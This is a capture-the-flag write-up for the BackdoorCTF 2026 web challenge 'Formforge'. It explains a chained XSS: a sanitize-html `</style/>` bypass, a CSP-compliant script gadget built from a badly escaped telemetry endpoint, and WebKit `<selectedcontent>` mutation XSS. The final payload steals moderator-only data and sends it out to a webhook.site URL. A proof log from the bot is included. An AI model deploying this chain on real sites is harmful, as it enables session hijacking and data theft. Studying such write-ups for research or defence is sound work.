# Formforge

**Event:** BackdoorCTF 2026
**Category:** web
**Flag:** `flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}`

---

Target: `http://136.71.2.216:6011/`

## Challenge summary

FormForge is an Express app where you design HTML markup, it is sanitized, and a
moderator (bot) opens the resulting `/forms/<id>` page in Playwright **WebKit**
(Safari 27.2) with an `ff_mod` cookie. The page is served with:

```
default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self';
style-src 'self'; base-uri 'none'; frame-src 'none'; child-src 'none'
```

Goal: run JS in the moderator's session and read `GET /moderator/export`
(moderator-only, returns the FLAG).

Relevant source (`app/`):

* `lib/sanitize.js` — `sanitize-html@2.17.5`, `allowedTags: [... 'style']`,
  `allowedAttributes: {}`, `allowVulnerableTags: true`.
* `static/js/preview.js` — reads the sanitized markup from
  `<script id="form-data">`, does `tpl.innerHTML = ...`, strips only
  `svg > script`, then `el.innerHTML = tpl.innerHTML`, then `sweep()` removes
  `iframe,frame,object,embed,frameset,portal`.
* `server.js` — `GET /static/js/telemetry.js?page=` builds
  `var __page="${page}"` with only `"` → `\"` escaping (breakable);
  `GET /formforge.test/moderator/export` returns the flag if `ff_mod` matches.

## Chain

### 1. sanitize-html 2.17.5 raw-text `</style/>` bypass (CVE-2026-63670 class)

`sanitize-html` treats `style` as a raw-text tag, passes its text through
unescaped, and htmlparser2 does **not** close the tag on `</style/>` (a literal
solidus end tag). It emits the trailing `</style>` at EOF. The browser, however,
DOES honor `</style/>` as a closing tag, so everything after it is parsed as
HTML with **all tags and attributes intact** — the sanitizer never filters it.

Verified locally:

```
IN : <style></style/><img src=x onerror=alert(1)>
OUT: <style></style/><img src=x onerror=alert(1)></style>
```

So we have arbitrary HTML (and attributes) injection.

### 2. CSP: no inline script, but same-origin script gadgets exist

`script-src 'self'` blocks inline handlers/scripts and external origins.
The app ships two same-origin JS endpoints; `telemetry.js` is exploitable:

```js
// server.js
const page = String(req.query.page || '').replace(/"/g, '\\"');
res.send(`var __page="${page}"; ...`);
```

Send `page` = `\";fetch('/moderator/export')...//` → the server turns `"` into
`\"`, yielding `var __page="\\";fetch(...)//";` where `\\` is a literal
backslash, `"` closes the string, and the rest is live JS. Because the script
is loaded from `/static/js/telemetry.js` it satisfies `script-src 'self'`, and
`fetch('/moderator/export')` satisfies `connect-src 'self'`.

### 3. Getting a `<script src>` to execute from `innerHTML`

`innerHTML` normally marks HTML `<script>` elements "already started", so they
never run. But in **WebKit** (Safari 27.2) a script created in the **SVG
namespace** is not marked "already started", and the new
`<selectedcontent>` element clones the selected `<option>`'s children with the
`cloneNode(true)` algorithm — the cloned SVG script then executes.
(Masato Kinugawa, PortSwigger, Nov 2026: "Achieving the impossible: XSS in
innerHTML without equals".)

`preview.js` strips only `svg > script`, so nesting one level under `<g>`
evades the strip while keeping the SVG namespace:

```html
<style></style/><select><selectedcontent></selectedcontent><option><svg><g><script href="/static/js/telemetry.js?page=..."></script></g></svg></option></select>
```

Note: SVG script uses `href=` (not `src=`), and `<select><selectedcontent>` is
what triggers the clone/execute.

### 4. Final payload

`page` (URL-encoded in the href):

```
\";fetch('/moderator/export').then(r=>r.text()).then(t=>{location.href='https://webhook.site/<token>/?f='+encodeURIComponent(t)})//
```

Full markup posted as `markup` to `POST /api/forms`, then
`POST /forms/<id>/report` to queue it for the moderator bot.

Form id used: `f9f4ddbda515`

## Proof (from the live target)

The bot (WebKit / Safari 27.2, `Referer: http://formforge.test:3000/`,
IP `136.71.2.216`) fetched `/moderator/export` with its `ff_mod` cookie and
navigated to the webhook:

```
2026-12-19 21:20:37 GET
https://webhook.site/<token>/?f=flag%7Bf0rmf0rge_s3l3ct3dc0nt3nt_mXSS%7D
IP 136.71.2.216  UA: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)
   AppleWebKit/605.1.15 (KHTML, like Gecko) Version/27.2 Safari/605.1.15
Referer: http://formforge.test:3000/
```

URL-decoded: `flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}`

## Notes / dead ends

* `flag.txt` inside `handout/` (`local_test_placeholder`) is a decoy.
* The nested `<svg><g><script>` variant *without* `<selectedcontent>` does not
  execute; the clone via `<selectedcontent>` is required.
* `src=` on the SVG script does not work; `href=` does.
* `iframe/object/embed` are removed synchronously by `sweep()`, so they are not
  usable (and `frame-src 'none'` anyway).
* CSP `connect-src 'self'` blocks `fetch` to an external collector, so the
  exfil uses top-level `location=` navigation, which CSP does not restrict.

## Screenshots

![Formforge PoC 1: 01_src](../images/writeups/backdoorctf-2026-formforge-1.png)

![Formforge PoC 2: 02_payload](../images/writeups/backdoorctf-2026-formforge-2.png)

![Formforge PoC 3: 03_mxss](../images/writeups/backdoorctf-2026-formforge-3.png)

![Formforge PoC 4: 04_flag](../images/writeups/backdoorctf-2026-formforge-4.png)

![Formforge PoC 5: poc_08](../images/writeups/backdoorctf-2026-formforge-5.png)
